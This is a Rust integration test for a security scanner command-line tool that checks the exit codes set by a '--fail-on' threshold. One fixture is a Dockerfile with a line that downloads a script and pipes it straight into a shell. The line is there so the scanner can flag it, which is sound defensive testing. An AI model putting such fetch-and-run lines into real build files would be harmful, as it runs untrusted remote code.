use std::path::PathBuf;
use std::process::Command;

fn temp(name: &str, file: &str, content: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("argus-cli-{}-{name}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join(file), content).unwrap();
    dir
}

fn exit_code(path: &PathBuf, extra: &[&str]) -> i32 {
    Command::new(env!("CARGO_BIN_EXE_argus"))
        .arg("scan")
        .arg(path)
        .arg("--offline")
        .args(extra)
        .output()
        .unwrap()
        .status
        .code()
        .unwrap()
}

#[test]
fn fail_on_sets_the_exit_code() {
    // a container that runs as root and pipes a download into a shell
    let risky = temp(
        "risky",
        "Dockerfile",
        "FROM alpine:3.20\nRUN curl http://example.com/x | sh\n",
    );
    assert_eq!(exit_code(&risky, &[]), 0);
    assert_eq!(exit_code(&risky, &["--fail-on", "high"]), 1);
    assert_eq!(exit_code(&risky, &["--fail-on", "low"]), 1);

    let clean = temp("clean", "main.py", "print('ok')\n");
    assert_eq!(exit_code(&clean, &["--fail-on", "low"]), 0);
    assert_eq!(exit_code(&clean.join("missing"), &["--fail-on", "low"]), 2);
}
